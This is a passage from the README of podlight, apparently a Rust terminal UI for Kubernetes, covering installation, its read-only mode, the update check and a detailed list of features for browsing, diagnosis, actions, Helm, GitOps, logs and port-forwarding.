<h1 align="center">podlight</h1>

<p align="center">
  <b>A fast terminal UI for Kubernetes, with a cluster doctor, cost estimates, a web UI and an MCP server for AI agents.</b><br>
  One Rust binary. Reads your kubeconfig. Works with any cluster and every CRD.
</p>

<p align="center">
  <a href="https://github.com/wutiphong/podlight/releases"><img alt="release" src="https://img.shields.io/github/v/release/wutiphong/podlight?include_prereleases&label=release"></a>
  <a href="https://github.com/wutiphong/podlight/actions/workflows/ci.yml"><img alt="CI" src="https://github.com/wutiphong/podlight/actions/workflows/ci.yml/badge.svg"></a>
  <a href="LICENSE"><img alt="license" src="https://img.shields.io/github/license/wutiphong/podlight"></a>
  <img alt="macOS | Linux" src="https://img.shields.io/badge/platform-macOS%20%7C%20Linux-informational">
</p>

<p align="center">
  <img src="docs/images/overview.png" alt="podlight opens on an overview of the cluster: health grade, nodes, pods, CPU and memory, monthly cost and every problem to look at" width="900">
</p>

## Quick start

```sh
brew install wutiphong/tap/podlight
podlight                 # the terminal UI, current context and namespace
podlight -A -c pods      # every pod in every namespace
podlight doctor -A       # health report for CI (exit 1 on errors)
podlight web             # the same cluster in your browser
```

Inside the TUI, `ctrl-p` lists everything you can do with the row under the cursor, `:` jumps to any resource (`:po`, `:deploy`, `:svc`...), `/` filters rows, `?` shows every key, and `esc` goes back.

## Highlights

<table>
<tr>
<td width="50%" valign="top">

**See what is broken, first**<br>
The overview grades the cluster and lists every error and warning. `:doctor` checks pods, workloads, services, ingresses, volumes and nodes, and scores each kind.

<img src="docs/images/doctor.png" alt="the doctor view: a grade per kind and a list of findings">

</td>
<td width="50%" valign="top">

**Every detail beside the list**<br>
The details pane shows owner, node, images, container states, conditions and recent events for the selected row, with CPU and memory sparklines.

<img src="docs/images/pods.png" alt="a pods list with the details pane of a pod stuck in ImagePullBackOff">

</td>
</tr>
<tr>
<td width="50%" valign="top">

**Xray a workload**<br>
`X` draws a deployment down to its ReplicaSets, pods and containers, with the Services, ConfigMaps, Secrets and PVCs around it.

<img src="docs/images/xray.png" alt="an xray tree of a deployment">

</td>
<td width="50%" valign="top">

**Learn the kubectl behind it**<br>
`ctrl-k` shows the API request behind the view, and the kubectl commands that print the same thing for the list and the selected row.

<img src="docs/images/explain.png" alt="ctrl-k shows the kubectl commands for the deployments view">

</td>
</tr>
<tr>
<td width="50%" valign="top">

**A web UI too**<br>
`podlight web` serves the same views, logs, shells and actions in the browser, on 127.0.0.1 behind a token.

<img src="docs/images/web.png" alt="the web UI overview page">

</td>
<td width="50%" valign="top">

**41 themes, previewed live**<br>
`:theme` previews each theme on a sample screen as you move through the list, and keeps the one you pick.

<img src="docs/images/themes.png" alt="the theme picker with a live preview">

</td>
</tr>
</table>

Also in the box:

| Feature | What it does |
| --- | --- |
| **Any resource** | Lists anything the API server serves, CRDs included, with `kubectl get`'s own columns. Short names work. |
| **Logs, shell, port-forward** | Follow logs across pods, shell, attach and debug into containers, copy files, port-forward and benchmark HTTP through it. |
| **Timeline** | What changed before it broke: events, rollouts, who last changed which fields, Helm and GitOps history, container exits, in order of time. |
| **GitOps** | Argo CD and Flux in one list with sync, health and why one fails; sync, suspend and resume; a warning before changing by hand what they manage. |
| **Actions** | Scale, restart, roll back, set image or resources, cordon and drain, trigger CronJobs, Helm rollback and uninstall, all with a confirm. |
| **Cost** | `podlight cost` and `:cost` estimate the monthly bill and the idle (requested but unused) part, by pod or namespace. |
| **RBAC** | What a ServiceAccount may do, and `:who-can delete pods`. |
| **MCP server** | `podlight mcp` gives AI agents the same features as MCP tools, read-only if you want. |
| **Safe browsing** | `--readonly` refuses every change to the cluster, in the TUI, the web UI and MCP. |
| **Your way** | Aliases, hotkeys, plugins, custom columns and skins in one YAML file. |

<p align="center">
  <img src="docs/images/theme-catppuccin-mocha.png" alt="catppuccin-mocha theme" width="49%">
  <img src="docs/images/theme-github-light.png" alt="github-light theme" width="49%">
  <img src="docs/images/theme-gruvbox-dark.png" alt="gruvbox-dark theme" width="49%">
  <img src="docs/images/theme-green-screen.png" alt="green-screen theme" width="49%">
</p>

## Install

```sh
brew install wutiphong/tap/podlight
```


podlight is in alpha: things work and are checked against real clusters (Kubernetes 1.37 and 1.38), but keys, the config file and the MCP tools may still change between releases. Report security problems privately, as [SECURITY.md](SECURITY.md) describes.

Each release archive carries a build attestation. To check that one was built by this repository's release workflow from the tagged source: `gh attestation verify podlight-vVERSION-TARGET.tar.gz --repo wutiphong/podlight`.

Or build from source with `cargo install --git https://github.com/wutiphong/podlight`, or run from a clone:

```
cargo run --release -- [--context NAME] [-n NAMESPACE | -A] [-c COMMAND] [--readonly]
```

`podlight web` serves the same cluster as a web page on 127.0.0.1 (see [Web UI](#features)), and `--web` serves it alongside the terminal UI.

`podlight mcp` gives AI agents podlight's features as MCP tools (see [MCP server](#features)), and `--mcp` serves them alongside the terminal UI.

**Update check.** The terminal UI and `podlight web` check for a newer release at most every six hours. When there is one, a ` ⬆ alpha.15 ` badge stays in the footer (and the header shows `→ alpha.15`; the web page shows a badge linking to the release notes), and a flash says how to upgrade (`brew upgrade podlight` for a Homebrew install, otherwise the release page).
- The check is one request to `https://api.github.com/repos/wutiphong/podlight/releases`. It sends no token and nothing about you or your clusters, only the request itself with `User-Agent: podlight/VERSION`.
- The answer is kept in `~/.local/state/podlight/update.json` (or under `$XDG_STATE_HOME`) for six hours; a newer podlight version (after an upgrade) checks again at once, and a podlight left open checks again as well.
- A failure (offline, rate limit) is silent.
- `podlight doctor`, `cost` and `mcp` never check.
- Turn it off with `update_check: false` in the config file or `PODLIGHT_NO_UPDATE_CHECK=1`.

`--readonly` (or `PODLIGHT_READONLY=1`) is for browsing a cluster you must not touch. It refuses deletes and kills, edits, scaling, restarts, rollbacks, sync, refresh, suspend and resume of Argo CD and Flux objects, node cordon, drain and shell, CronJob trigger and suspend, editing ConfigMap and Secret data, Helm install, upgrade, rollback and uninstall, adding and removing Helm repositories, and shell, attach and debug (updating the repository indexes stays allowed: it changes only helm's cache). The MCP server hides and refuses its write tools (delete, kill, scale, restart, rollback, set image or resources, ConfigMap and Secret data, GitOps, node and CronJob actions, force finalize, replace, apply, Helm install, upgrade, rollback and uninstall, adding a Helm repository, exec, pod file copies, ServiceAccount kubeconfigs, plugins). Port-forwarding and reading (logs, YAML, decoded secrets) still work, as do changes to local files only (the theme and columns, and managing kubeconfig contexts in `:ctx`; the web UI refuses the context changes in read-only mode), and HTTP benchmarks through a port-forward send only GET or HEAD. The footer shows a red READ-ONLY badge.

It reads your kubeconfig (`$KUBECONFIG` or `~/.kube/config`). Browsing and most actions talk to the API server directly. `kubectl` on `PATH` is needed only for edit, shell, attach, debug, copy, and apply/diff (and kustomize builds) of local manifests.

## Features

<details>
<summary>Every feature, in detail</summary>

**Overview (home screen)**
- podlight opens on an overview of the whole cluster:
  - the doctor grade and the weakest kinds
  - node and pod counts, and cluster CPU and memory use
  - the monthly cost estimate, idle cost, and the most expensive namespaces
  - every node with its CPU%, MEM% and doctor findings
  - every error and warning to look at
- Enter describes the object behind a problem. `D` and `$` open the full doctor and cost reports.
- It rescans every 60 seconds, and `ctrl-r` rescans now.
- Other views open on top of the overview, so `esc` returns to it. `:overview [ns]` reopens it, scoped to a namespace if you give one.
- Start somewhere else with `-c` and a `:` command, for example `podlight -c pods` or `podlight -c "xray shop"`, or every time with `start:` in the config file. The overview stays underneath, so `esc` goes back to it. Commands that do something rather than open a view (`quit`, `ctx NAME`, `theme NAME`, `mouse`, `notify`, `web`, `mcp`, `kubectl`, `new`, `pf` with arguments) are refused at startup, as is `help`. The view opens once the API server's resources are known (a moment after startup), unless you have pressed a key first. `-c overview` opens only the overview.

**Browsing**
- `ctrl-p` opens the action menu: everything you can do with the selected row, then every command and resource. Type to search; each entry shows its shortcut so you can learn it.
- `ctrl-k` (or `:kubectl`) shows how the view on screen gets its data: the API request, and the kubectl (or helm) commands that print the same thing, for the list and for the selected row. Views podlight computes itself (doctor, cost, overview) list the reads they are built from.
- Lists any resource the cluster serves, CRDs included. It uses the API server's Table format, so columns match `kubectl get`.
- Lists are read in pages of 500, as kubectl does: the first rows show at once, and the title says `loading 1500 of ~12000` until the rest are in. A list whose later page fails keeps the rows it has, says `incomplete`, and polls instead of watching.
- Resources are found through API discovery, so short names work: `:po`, `:deploy`, `:svc`, `:ns`, `:no`, `:cm`.
- The `:` prompt lists what completes the word being typed, under the prompt. That covers commands, aliases and resources, then their arguments: namespaces (read from the cluster, or the ones visited if listing them is not allowed), contexts for `:ctx`, kinds for `:xray`, theme names, `on`/`off`, `who-can` verbs and resources. Words starting with what you typed come first, then words containing it. `tab` fills in the highlighted one and steps to the next on each press; `shift-tab` goes back.
- Lists are live: after the first list, podlight watches it (as `kubectl get -w` does), so a change shows within a second and only the changed rows travel. The title says `live`, or `reconnecting` after the connection drops. AGE keeps counting, CPU/MEM and WARN refresh every 5 seconds, and the list is read again every 5 minutes and whenever the watch ends. Only the view on top watches; a list you come back to is read again.
- A list that cannot be watched (the server or your RBAC refuses `watch`, or `watch: false` in the config) refreshes every 2 seconds instead, and keeps your selection; the title says `every 2s`. A list that takes long to load (thousands of pods, a slow API server) refreshes less often: no sooner than five times as long as its last load took.
- The mouse, when turned on (`mouse: true` in the config, or `:mouse` for the session; off by default so the terminal's own text selection keeps working): the wheel scrolls tables, text views (YAML, describe, logs), help, the action menu, the overview and pulses (over the details pane, the pane), a click selects a row, a click on a column header sorts by it (again to reverse), a double click opens the row as Enter does, and a right click opens the action menu for the row. While it is on, select text with Shift-drag (Option-drag in iTerm2, Fn-drag in macOS Terminal).
- Drill down with Enter: namespace → pods, deployment/sts/ds/rs/job/service → its pods (by selector), node → pods on it, pod → containers.
- A details pane beside every list (on terminals 120+ columns wide; `i` toggles it). For the selected row it shows:
  - key facts: owner, node, IP, images, replicas, ports, schedule
  - a 15-minute CPU/MEM sparkline for pods and nodes
  - container states and restarts
  - conditions, with unhealthy ones in red
  - recent events
  - the latest doctor errors and warnings for that object
  The pane refreshes every 5 seconds.
- Why is it not running (`!` on a pod, a Deployment, StatefulSet, DaemonSet, ReplicaSet or Job, a pod's container, or a doctor finding about one): one view that puts together what is otherwise read from describe, events, the nodes and the logs. Each finding has a title (in the error or warning color), its evidence and the key to press next, in the order things block a pod:
  - not scheduled: the scheduler's last message as it is, then one line per node (at most 20, the rest counted) with what stops it there: an untolerated taint, an unmatched `nodeSelector` or required node affinity, cordoned, or its free CPU and memory (allocatable minus the requests of the unfinished pods on it, from one list of every node's pods) against the pod's requests, e.g. `kind-worker: needs 2 CPU, 0.4 free`; a PersistentVolumeClaim that is not bound, its storage class and whether that class exists;
  - containers not created: a ConfigMap or Secret that does not exist, or a key missing in one (checked against the API; only whether the Secret and key exist is read out, never their values), and volumes that will not mount;
  - images that cannot be pulled, with the kubelet's message and, when it says not found or unauthorized, the pod's `imagePullSecrets` and whether each exists;
  - crashes: the last exit's reason, code (named when it has a common meaning: 1 application error, 127 command not found, 137 killed, 139 segfault, 143 terminated...) and when, `OOMKilled` with the memory limit and the last metrics-server reading, and the last 20 lines of the log of the run that ended;
  - probes that fail (`Unhealthy` events), with the probe and how often it failed; a pod stuck terminating, with its finalizers and whether its node is ready; a pod that failed or was evicted, with the reason;
  - on a workload: pods that could not be created (`FailedCreate` on it or its ReplicaSets: a full ResourceQuota, a LimitRange, a webhook, a missing ServiceAccount), a stuck rollout (`ProgressDeadlineExceeded`), replicas ready against wanted, a Job's `BackoffLimitExceeded`, then the checks above for each pod that is not ready (at most 5).
  - When nothing is found: `Nothing wrong found: Running, 2/2 ready, 0 restarts`. Without permission to list nodes the scheduler's message stands alone, and says so. `ctrl-r` checks again. The web UI has a **Why** tab on the same kinds (next steps name its buttons), and MCP a `why` tool.
- `!` on a Gateway, an HTTPRoute, GRPCRoute, TLSRoute, TCPRoute, UDPRoute or an Ingress follows a request: GatewayClass, Gateway, listener, attachment, Service and ready pods (for an Ingress its class, address, certificates and Services), and names each step where requests stop: a controller that has not picked it up, a hostname or namespace no listener takes, an expired certificate, a wrong port, a missing ReferenceGrant, no ready pod. On a Gateway it lists the routes that name it. It reads the objects and their conditions; no request is sent.
- `!` on a HorizontalPodAutoscaler or a KEDA ScaledObject says why it does not scale: what each metric asks for, no metrics, a request that is not set, a missing target, two autoscalers on one workload, held at its maximum, waiting for its window, too small a difference, pods that are not ready, scaled to zero by hand, paused, a failing trigger. `!` on the workload says when its autoscaler holds it back, and `s` (scale) says when an autoscaler will change the number back.
- The doctor reports ingress-nginx, which gets no security fixes since March 2026, routes and Gateways their controller refuses, and autoscalers that cannot work.
- Events:
  - `:events [ns|all]` lists events newest first, with warnings in yellow. `:warnings` shows warnings only, and `W` toggles that.
  - `enter` on an event jumps to its object, and `E` on any row lists that object's events.
  - Pod lists get a `WARN` column: the number of warning events for that pod in the last hour.
- RBAC:
  - `enter` on a Role or ClusterRole lists its rules.
  - `enter` on a RoleBinding or ClusterRoleBinding shows its role and subjects. `enter` on the role or a subject goes on from there.
  - `enter` on a ServiceAccount lists everything it may do, with the binding and role each rule comes from.
  - `:who-can VERB RESOURCE [ns|all]` (e.g. `:who-can delete pods`, `:who-can patch deployments.apps`) lists the subjects allowed, and through which binding (a name without a group is the resource the cluster serves under it, the core group's first, so `pods` is not metrics.k8s.io's `pods`; a short name or kind such as `deploy` or `Pod` stands for its plural, as in kubectl); NAMES shows when a rule allows it only on named objects (`resourceNames`). Policies include the bindings to the groups the API server puts the subject in (`system:serviceaccounts`, `system:serviceaccounts:NS` and `system:authenticated` for a ServiceAccount, `system:authenticated` for a User). Policies and who-can work with RBAC read access to one namespace only: lists you may not read are left out and named at the top (for a ServiceAccount, its namespace's RoleBindings stand in for the cluster-wide list).
  - Short names `cr`, `rb`, `crb`.
- Relations:
  - `o` jumps to the object's owner (pod → ReplicaSet → Deployment, Job → CronJob).
  - `U` lists the pods that use a ConfigMap, Secret, PVC or ServiceAccount, and how (volume, env, envFrom, imagePullSecret).
  - `X` (xray) opens the xray view (below) for a deployment, statefulset, daemonset, replicaset, job, cronjob, service or pod, fully open.
- Several namespaces at once: `:pods shop,shop-db`, `:workloads a,b`, or `-n a,b` at start (spaces around the commas are fine, at most 20). Each namespace is listed and the rows merged, with a NAMESPACE column; row actions use the row's own namespace, and a namespace that fails (missing, forbidden) is left out with a message naming it. A favorite may be a set (`"shop,shop-db"`). `:events`, `:helm`, `:doctor`, `:cost`, `:pulses` and `:xray` take one namespace or all.
- Manage kubeconfig contexts in `:ctx`, without kubectl: `R` renames one, `ctrl-d` deletes one (with its cluster and user when no other context uses them), `D` makes it kubectl's default (`current-context`; enter switches podlight only), and `a` or `:ctx add PATH` adds the contexts, clusters and users of another kubeconfig file (a cloud download, a kind file), renaming clashes to `NAME-2` and making its relative file paths absolute. The DEFAULT column marks kubectl's context. Each change re-reads the file, refuses if the context changed meanwhile, writes it atomically with its mode kept (in place where it cannot be replaced: a bind-mounted file, or a folder that takes no new file), and saves the file as it was to `FILE.podlight-backup` (0600) before the first change of a run (to `kubeconfig-FILE-HASH.podlight-backup` in the state directory, `~/.local/state/podlight`, when the folder takes no new file). A file already in `$KUBECONFIG` is refused by `a`: its contexts are there already. With several files in `$KUBECONFIG`, a context changes in the file that defines it, and new ones go to the first.
- Switch namespaces with `1`–`9`: the config's `favorites`, or without them the namespaces you visited with this context, first seen first (up to nine). The header lists the first eight beside the keys, and `0` shows all namespaces. A hotkey on a digit wins over its favorite.
- `O` chooses a list's columns: every column the API server sends (wide ones too) with a checkbox; `space` shows or hides one, `J`/`K` move it, and the list follows as you go. `enter` saves the choice as the resource's `columns:` entry in the config file (only that block is rewritten; comments inside it are not kept), `r` goes back to the default columns, `esc` cancels. It works in `--readonly`, since it changes only the config file. Hidden columns still count for the filter, sorting and the faults view.
- Filter rows, sort by any column, wide columns, and switch between contexts. `N`, `A`, `C` and `M` sort by name, age, CPU and memory; `>` and `<` sort by the next or previous column on screen, and `S` reverses the order. The sorted column's header has an arrow. Ages (`3d4h`), quantities (`250m`, `64Mi`) and numbers inside text (`pod-2` before `pod-10`, `1/2` before `2/2`) sort by their value, and empty cells (`<none>`, `n/a`) go last either way. Filter forms:
  - `/text`: rows with a cell the text matches as a regular expression, any case: `/web`, `/^api-`, `/\b0/\d+` (a READY of 0). Text that is not a valid regex, such as a half-typed `web-(`, is matched as written; for a literal `.` in a valid one, write `\.`. The web UI's filter box works the same way.
  - `/!text`: rows without a match (`/!\b0/\d+`: deployments with a pod ready).
  - `/-f text`: fuzzy match on the name, best match first.
  - `/-l app=web`: list again with that label selector, on the server. `esc` restores the previous selector.
  - `ctrl-z`: only rows that look unhealthy (a bad or stuck status, unready containers, a doctor warning).
- Copy a name (`Y`), a namespace/name (`ctrl-y`), or a whole YAML, describe or log view (`Y`) to the clipboard. This works over SSH through OSC 52. The message says how: `Copied 12 lines (pbcopy)` when a local clipboard tool took it, or `Sent ... to the terminal's clipboard (OSC 52 ...)` when only the terminal can set it (over SSH, or with no tool), since terminals do not say whether they did; inside tmux that needs `set-clipboard on`.
- Rows are colored by status: red for errors, yellow for pending, gray for completed.

**Actions**
- Describe, YAML (without managedFields), edit (`kubectl edit`), and delete with a confirmation.
  - Describe uses `kubectl describe` when kubectl is installed.
  - Otherwise it uses a built-in describe: metadata, sections for pods, workloads, services, nodes, configmaps and secrets, spec and status for other kinds, and events.
  - Set `PODLIGHT_DESCRIBE=builtin` or `kubectl` to choose.
- Mark rows with `space`. Delete, restart, cordon and uncordon then act on every marked row at once.
- Rollout restart deployments, statefulsets and daemonsets. Like `kubectl rollout restart`, it bumps an annotation on the pod template.
- Roll back a deployment to its previous revision, or roll its owner back to a chosen ReplicaSet (`u`). Like `kubectl rollout undo`, it copies the older ReplicaSet's pod template into the deployment.
- Diff between revisions (`=`), to see what a rollout changed before rolling back, or instead of it:
  - on a Deployment, StatefulSet or DaemonSet: its current pod template against the one before (from its ReplicaSets or ControllerRevisions);
  - on a ReplicaSet: its template against its Deployment's current one, which is what `u` would change; with two ReplicaSets marked (`space`), those two;
  - in a Helm release's history: that revision against the one before, values or manifest (asked first); with two revisions marked, those two. Manifests are compared document by document (kind, namespace and name), so a moved document is no change;
  - `:diff KIND/NAME [FROM [TO]]` compares any two revisions by number (`:diff deploy/web 3 5`, `:diff sts/db 2` against the current one, `:diff helm/web 2 manifest`, `-n NS` for another namespace).
  - The template is written as YAML with sorted keys, without the `pod-template-hash` and `controller-revision-hash` labels and the revision annotation (`restartedAt` stays: a restart is a change). The view colors added and removed lines; `/`, `w`, `Y` and `ctrl-s` work as in other text views, and `u` rolls back to the left-hand (older) revision of a Deployment or Helm release, after a confirm.
  - The web UI has a **Revisions** tab on Deployments, StatefulSets and DaemonSets (each revision with its age, change cause and images, a **Diff** with the one before, or two checked to compare), and a **Diff** tab and buttons in a Helm release's history; MCP has `diff_revisions`.
- Set container images (`I`) and resize CPU/memory requests and limits (`R`) on pods, deployments, statefulsets, daemonsets, replicasets and cronjobs. The image prompt starts with the current values, e.g. `app=nginx:1.27`. Workloads roll out the change. A pod is resized in place, without a restart, through the `resize` subresource (Kubernetes 1.35+). When the pod sets requests or limits for all its containers together (`spec.resources`), the form says what they are, and YAML (`e`) changes them: the pod's requests replace the sum of the containers', and its limits cap them all, while each container's own limit still applies.
- `R` opens a form with a row per container and a field for its CPU request, CPU limit, memory request and memory limit, filled with the current values:
  - arrows and `tab` move between fields, and typing replaces the value (`250m`, `1`, `512Mi`, `1Gi`; empty = unset)
  - `+` and `-` step through common values (CPU 10m–8 cores, memory 32Mi–16Gi), and `=` sets a limit to its request
  - `del` unsets a field and `ctrl-r` puts back the values it opened with
  - changed values are highlighted, and a value that is not a quantity or a limit below its request is shown in red and stops `enter` from applying
- Force finalize (`ctrl-x`, after a confirmation): remove the finalizers of an object stuck in deletion. podlight refuses if the object is not being deleted.
- Kill pods (`K`, after a confirmation, on the marked pods or the selected one): delete them at once with a grace period of 0, like `kubectl delete --force --grace-period=0`, for a pod stuck in Terminating. The containers get no time to stop, and a StatefulSet may start a replacement while the old pod still runs on a node that cannot be reached.
- Kubeconfig for a ServiceAccount (`K`): writes a kubeconfig signed in with a token from the TokenRequest API, valid for the hours you type. The file is written to the dump dir with mode 0600, and the token is never shown on screen.
- Scale deployments, statefulsets and replicasets through the `/scale` subresource. The prompt shows the current replica count.
- Nodes: cordon, uncordon and drain. `n` first shows what a drain would do, from reads only, and `enter` there asks before it drains (the report never stops you; `ctrl-r` checks again):
  - pods a PodDisruptionBudget refuses now, by the API server's own rules, and those it lets go only in turns
  - pods without a controller, which nothing recreates, and volumes only this node can use
  - workloads whose only ready pods are on the node, and temporary volumes deleted with their pods
  - replacements no other node has room for, from requests, taints, node selectors and required node affinity (pod anti-affinity, topology spread and volume zones are not counted)
  - what could not be checked, for example without permission to list PodDisruptionBudgets. The web UI shows the same report in **More… → Drain** (read-only mode has a **Drain check** button), and MCP has `drain_check`.
- Drain cordons the node and evicts every pod except DaemonSet and static pods through the Eviction API, so PodDisruptionBudgets are respected and refused evictions are reported.
- CronJobs: run one now (creates a Job from its template, like `kubectl create job --from=cronjob/NAME`), and suspend or resume its schedule.
- Secrets: show the decoded values. Multi-line values are shown as blocks, binary values as their size.
- ConfigMaps and Secrets: `v` edits the data as plain keys and values in `$EDITOR` (a Secret's decoded, encoded again on save; multi-line values as `|` blocks). On save podlight lists what changed (changed, added, removed keys) and asks, then sends only those keys, with the resourceVersion it read, so a change made meanwhile is refused instead of overwritten. Binary values are listed in a comment and kept; numbers and booleans become text (quote a value to keep it exactly as typed); immutable objects are refused. The file the editor opens is private (0600) and deleted when it exits.

**Workloads**
- `:workloads [ns|all]` (or `:wl`) lists deployments, statefulsets, daemonsets, jobs and cronjobs in one table: KIND, NAME, READY, STATUS (`Running`, `NotReady`, `ScaledDown`, `Complete`, `Failed`, `Suspended`, `Active N`, `Scheduled`), INFO (up-to-date and available replicas, a job's completions and duration, a cronjob's schedule and last run) and AGE.
- Each row takes the keys of its kind: `enter` shows its pods, `l` its logs, `d`/`y`/`e` describe, YAML and edit, `r` restart, `s` scale (or suspend a cronjob), `t` runs a cronjob, `u` rolls a deployment back, `I`/`R` set images and resources, `X` xray, `ctrl-d` delete. Marking rows works only in single-kind lists.
- `ctrl-z` keeps the faulty ones (`NotReady`, `Failed`, short of replicas), and `0` switches to all namespaces.

**Xray**
- `:xray [kind] [ns|all]` shows a namespace's workloads as one tree: Deployments → ReplicaSets → Pods → containers, StatefulSets, DaemonSets, CronJobs → Jobs → Pods, and the Jobs, ReplicaSets and Pods nothing owns. Under each pod are the ConfigMaps, Secrets and PVCs it uses, and under each workload the Services that select its pods and the Ingresses that route to them. `:xray deploy`, `:xray svc all` show one kind as the roots; with `all`, the roots are grouped by namespace.
- Every node is colored by its health: a workload short of ready replicas, a failed job, a pod in CrashLoopBackOff or ImagePullBackOff, a container that exited with an error, a ConfigMap, Secret or PVC a pod references that does not exist (or a PVC not bound), a Service that selects no ready pod. A parent says how many problems are below it, and the branches with problems open by themselves.
- `→`/`enter` open a node, `←` closes it (or goes to its parent), `*` opens everything below; `/` filters by name and keeps the way to each match; `ctrl-z` shows only the branches with problems.
- Each node takes its kind's keys, as on a row of its own list: `d` describe, `y` YAML, `e` edit, `l` logs, `s` shell (on a container node, into that container), `r` restart, `ctrl-d` delete and the rest. `ctrl-s` saves the tree as text. It lists again every 5 seconds; open nodes and the cursor stay where they are. Secrets are read as metadata only.

**Timeline** (what changed before it broke)
- `:timeline [ns|all] [-s 6h]` puts what the cluster still remembers in one list, newest first: events, new revisions of workloads with the images that changed, the last change by each writer of an object (who, when and which fields, never the values), Helm revisions, Argo CD and Flux syncs, containers that ended with their exit code, nodes that went bad, and the changes you made from podlight. The default window is an hour, at most 30 days.
- With an object selected in a list, `:timeline` is about that object and what belongs to it: its ReplicaSets and pods (also those already gone), the ConfigMaps and Secrets they use, their node, and the Helm release or GitOps object it comes from.
- `c` keeps only changes, `W` only warnings, `=` diffs the revision a row made with the one before, `enter` describes the object, `ctrl-r` reads again. It does not refresh on its own.
- Nothing is recorded, so it shows only what is left: a cluster keeps events about an hour, of an object's changes only the last one by each writer is known, and deleted objects are gone. The box above the list says how far back it reaches and what could not be read.
- The web UI has a **Timeline** page and tab, and MCP a `timeline` tool.

**GitOps** (Argo CD and Flux)
- `:gitops [ns|all]` lists Argo CD Applications and Flux Kustomizations and HelmReleases together: sync, health, revision, whether suspended (`manual`: Argo CD without automated sync) and the error, failing ones first. It reads the tools' own objects from the API server: neither tool's CLI, server or login is needed.
- `!` says why one fails: the failed sync and each resource the API server refused, error conditions, resources out of sync or unhealthy, a Flux source or dependency that is not ready. `enter` lists what it manages, and `v` opens the Helm release of a HelmRelease.
- `s` syncs (Flux: reconciles, its source first), `z` suspends or resumes, both after a confirmation; `r` has Argo CD compare with Git again. podlight never asks Argo CD to prune; a Flux Kustomization with `spec.prune` deletes what left Git, and the confirmation says so.
- Before you change an object that one of them manages (edit, scale, image, resources, data, rollback, restart, delete, or its Helm release), podlight says who manages it and what becomes of your change: back at once, at the next run, or only at the next sync. It never stops you. Argo CD set to track by label only cannot be recognized.
- The web UI has a **GitOps** page, **Why** and **Managed** tabs and the actions under **More…**; MCP has `gitops` and `gitops_action`.

**Helm**
- `:helm [ns|all]` lists Helm 3 releases with their revision, status, chart and app version.
- Enter shows a release's history. `v` shows the user-supplied values of a revision, and `m` its rendered manifest.
- Browsing reads the Secrets Helm stores releases in, so it needs no `helm` binary.
- `r` rolls back (to the previous revision from the list, or to the selected one from the history). `ctrl-d` uninstalls. Both ask first and run the `helm` CLI, which must be on `PATH`.
- `e` opens a release's user-supplied values in `$EDITOR`; on save it asks, then upgrades the release with them (`helm upgrade` at the same chart version). The edited values replace the current ones, so a key you delete goes away. Unchanged values run nothing, and values that are not a YAML mapping are refused.
- `U` lists the versions of the release's chart in the added repositories (the current one marked); `enter` on one edits the values the same way and upgrades to that version.
- The chart of a release is looked up in the added repositories, since a release does not record where it came from. When no repository or several have it, podlight asks for the chart reference (`repo/chart`, `oci://...`, a path or a URL).
- `:charts [term]` (or `i` in `:helm`) searches the added repositories. `enter` asks for the release name, the namespace and, optionally, the version in one line, opens the chart's default values in `$EDITOR`, then installs (`--create-namespace`, so a new namespace is fine). `v` shows a chart's default values.
- `:repos` lists the chart repositories: `a` adds one (name and URL), `u` updates every index, `ctrl-d` removes one.
- Values reach helm on its stdin, never in a file it keeps; the file the editor opens is private (mode 0600) and deleted as soon as the editor exits. Installs and upgrades do not `--wait`: helm returns once the objects are created, and the list refreshes.

**Logs and shell**
- Logs of a pod, of one container, of every container in a pod, or of every pod in a workload (deployment, sts, ds, rs, job, service; up to 20 pods). Lines from several sources are tagged with `[pod/container]` and merged in timestamp order, not arrival order.
- Follow, previous logs, search, wrap, timestamps on/off, and a time window: the last 500 lines, or the last 1m, 5m, 15m, 30m or 1h.
- `/` in logs keeps only the lines that match, as a regular expression in any case, and `/!text` keeps the ones that don't: `/error|warn`, `/\b5\d\d\b`, `/!healthz`. The title shows how many lines are left, and `Y` and `ctrl-s` copy and save only those. Text that is not a valid regex is matched as written. In YAML and describe views, `/` searches with the same rules and `n`/`N` move between matches. The web UI's log filter works the same way, and so does the MCP `logs` tool's `filter`.
- JSON logs: `J` lays out each line that is a JSON object or array (after its timestamp and `[container]` tag) as indented, colored JSON, and other lines stay as they are. `|` runs a jq filter over the JSON lines: `.msg`, `select(.level=="error") | .msg`, `{level, path: .req.path}`. Strings come out raw, as with `jq -r`. Lines that are not JSON, and lines the filter fails on, are skipped and counted in the title. `/` then filters what jq gives, and `esc` clears `/`, then the jq filter. The jaq engine is built into podlight, so no `jq` binary is needed; a filter runs in a process of its own, which is ended after 10 seconds or 1 GiB of memory, so one that never ends does not hold up the screen or keep a CPU core. The web UI's logs tab has a `pretty JSON` box and a jq field, and the MCP `logs` tool takes `jq` and `pretty_json`.
- Save any log, YAML or describe view to a file with `ctrl-s`. Files go to `$PODLIGHT_DUMP_DIR`, or to `saved` in the state directory (`~/.local/state/podlight/saved`, or under `$XDG_STATE_HOME`), readable only by you (folder 0700, files 0600) since they can hold decoded Secrets; the full path is shown after saving.
- Shell into a container (`kubectl exec`, bash if available, else sh).
- Root shell on a node (`s` on a node), after a confirmation:
  - A temporary privileged pod is pinned to the node with host PID and network, and enters the node's namespaces with `nsenter`.
  - `kubectl run --rm` deletes the pod when you exit.
  - The pod runs in `default`, or in `$PODLIGHT_NODE_SHELL_NAMESPACE`. Its image is the debug image.
- Scan a workload's images for vulnerabilities (`V` on pods, deployments, statefulsets, daemonsets, replicasets and cronjobs). This runs `trivy` or `grype`, whichever is installed; set `PODLIGHT_SCANNER=trivy|grype` to choose. The report shows severity counts per image and the findings, worst first, with fixed versions.
- Copy files in and out of a pod or container (`ctrl-t`, via `kubectl cp`, so the container needs `tar`). Mark the pod side with a leading `:`: `:/etc/app.conf ./app.conf` downloads, and `./app.conf :/tmp/app.conf` uploads.
- Attach to a container's main process (`T`, `kubectl attach`).
- Debug a pod (`D`): add an ephemeral container that shares the target container's processes (`kubectl debug --target`). The image defaults to busybox and is set with `PODLIGHT_DEBUG_IMAGE`. podlight asks first, because the container stays in the pod spec until the pod is replaced.

**Port-forward**
- Port-forward pods, containers or services. It runs inside podlight, with no kubectl process.
- For a service it picks a running pod behind it (a Ready one that is not being deleted, when there is one) and resolves named target ports.
- The prompt takes several pairs at once: `8080:80, 9090`.
- Auto-forward: a pod or service annotated with `podlight.io/port-forwards: "8080:80, 9090"` starts those forwards on `F` with no prompt. The ports are pod ports.
- `:pf` lists active forwards. `enter` opens one in the browser (`http://localhost:PORT`), and `ctrl-d` stops one.
